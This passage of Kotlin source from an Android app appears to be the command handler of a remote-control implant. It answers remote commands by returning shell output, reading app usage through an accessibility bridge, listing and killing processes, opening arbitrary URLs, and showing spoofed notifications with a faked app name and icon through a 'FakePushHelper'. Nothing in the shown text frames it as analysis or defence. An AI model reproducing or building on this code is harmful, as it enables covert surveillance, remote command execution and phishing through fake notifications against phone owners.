                        val finalResult = if (raw.isEmpty()) "(выполнено, код: ${if (exited) process.exitValue() else -1})" else raw
                        val result = finalResult.jsonEscape()
                        reply("{\"type\":\"event\",\"event\":\"shell_result\",\"result\":\"$result\"}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: "error").jsonEscape()
                        reply("{\"type\":\"event\",\"event\":\"shell_result\",\"result\":\"Error: $msg\"}")
                    }
                }
            }

            "read_app_usage" -> {
                if (!team159.cc.bg.UiAssistBridge.isConnected()) {
                    reply("{\"type\":\"event\",\"event\":\"app_usage_error\",\"error\":\"a11y_unavailable\"}")
                } else {
                    val entries = team159.cc.perms.ForegroundTracker.topNJson(5)
                    reply("{\"type\":\"app_usage\",\"entries\":$entries}")
                }
            }

            "read_processes" -> scope.launch(Dispatchers.IO) {
                val am = context.getSystemService(Context.ACTIVITY_SERVICE) as? android.app.ActivityManager
                val procs = am?.runningAppProcesses ?: emptyList()
                val pm = context.packageManager
                val sb = StringBuilder("[")
                var first = true
                for (proc in procs) {
                    if (!first) sb.append(',')
                    first = false
                    val label = try {
                        pm.getApplicationLabel(pm.getApplicationInfo(proc.processName, 0)).toString()
                    } catch (_: Exception) { proc.processName }
                    val impLabel = when {
                        proc.importance <= 100 -> "foreground"
                        proc.importance <= 125 -> "fg_service"
                        proc.importance <= 300 -> "visible"
                        proc.importance <= 400 -> "perceptible"
                        proc.importance <= 600 -> "service"
                        else -> "cached"
                    }
                    sb.append("{\"pid\":${proc.pid}")
                    sb.append(",\"pkg\":\"${proc.processName.jsonEscape()}\"")
                    sb.append(",\"label\":\"${label.jsonEscape()}\"")
                    sb.append(",\"importance\":${proc.importance}")
                    sb.append(",\"imp_label\":\"$impLabel\"}")
                }
                sb.append("]")
                reply("{\"type\":\"event\",\"event\":\"processes_list\",\"processes\":$sb}")
            }

            "kill_process" -> {
                val pkg = obj.optString("pkg", "").trim()
                if (pkg.isEmpty()) {
                    reply("{\"type\":\"event\",\"event\":\"process_killed\",\"ok\":false,\"error\":\"no_pkg\"}")
                } else {
                    val am = context.getSystemService(Context.ACTIVITY_SERVICE) as? android.app.ActivityManager
                    am?.killBackgroundProcesses(pkg)
                    reply("{\"type\":\"event\",\"event\":\"process_killed\",\"ok\":true,\"pkg\":\"${pkg.jsonEscape()}\"}")
                }
            }

            "toggle_flashlight" -> {
                val on = obj.optBoolean("on", false)
                val cm = context.getSystemService(Context.CAMERA_SERVICE)
                    as? android.hardware.camera2.CameraManager
                val cameraId = try {
                    cm?.cameraIdList?.firstOrNull { id ->
                        cm.getCameraCharacteristics(id)
                            .get(android.hardware.camera2.CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
                    }
                } catch (_: Exception) { null }
                if (cm == null || cameraId == null) {
                    reply("{\"type\":\"event\",\"event\":\"flashlight_state\",\"on\":false,\"error\":\"no_camera\"}")
                } else {
                    try {
                        cm.setTorchMode(cameraId, on)
                        reply("{\"type\":\"event\",\"event\":\"flashlight_state\",\"on\":$on}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: "error").replace("\"", "'")
                        reply("{\"type\":\"event\",\"event\":\"flashlight_state\",\"on\":false,\"error\":\"$msg\"}")
                    }
                }
            }

            "set_brightness" -> {
                val level = obj.optInt("level", -1)
                if (level < 0 || level > 255) {
                    reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":false,\"error\":\"invalid_level\"}")
                } else if (!android.provider.Settings.System.canWrite(context)) {
                    reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":false,\"error\":\"no_permission\"}")
                } else {
                    try {
                        android.provider.Settings.System.putInt(context.contentResolver,
                            android.provider.Settings.System.SCREEN_BRIGHTNESS_MODE, 0)
                        android.provider.Settings.System.putInt(context.contentResolver,
                            android.provider.Settings.System.SCREEN_BRIGHTNESS, level)
                        reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":true,\"level\":$level}")
                    } catch (e: Exception) {
                        val msg = (e.message ?: "error").replace("\"", "'")
                        reply("{\"type\":\"event\",\"event\":\"brightness_set\",\"ok\":false,\"error\":\"$msg\"}")
                    }
                }
            }

            "open_url" -> {
                val url = obj.optString("url", "").trim()
                if (url.isBlank()) {
                    reply("{\"type\":\"event\",\"event\":\"url_opened\",\"ok\":false,\"error\":\"no_url\"}")
                } else {
                    Handler(Looper.getMainLooper()).post {
                        try {
                            val intent = Intent(Intent.ACTION_VIEW, android.net.Uri.parse(url))
                                .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                            context.startActivity(intent)
                            reply("{\"type\":\"event\",\"event\":\"url_opened\",\"ok\":true,\"url\":\"${url.jsonEscape()}\"}")
                        } catch (e: Exception) {
                            val msg = (e.message ?: "error").replace("\"", "'")
                            reply("{\"type\":\"event\",\"event\":\"url_opened\",\"ok\":false,\"error\":\"$msg\"}")
                        }
                    }
                }
            }

            "show_notification" -> {
                val title       = obj.optString("title", "").trim()
                val text        = obj.optString("text", "").trim()
                val pkg         = obj.optString("pkg", "").trim().takeIf { it.isNotBlank() }
                val url         = obj.optString("url", "").trim().takeIf { it.isNotBlank() }
                val fromApp     = obj.optBoolean("fromApp", false)
                val clickAction = obj.optString("clickAction", "")
                val iconData    = obj.optString("iconData", "").trim().takeIf { it.isNotBlank() }
                val (ok, error) = team159.cc.bg.FakePushHelper.show(
                    context, title, text, pkg, url, fromApp, clickAction, iconData
                )
                reply("{\"type\":\"event\",\"event\":\"notification_shown\",\"ok\":$ok,\"error\":\"${error.jsonEscape()}\"}")
            }
        }
    }

}



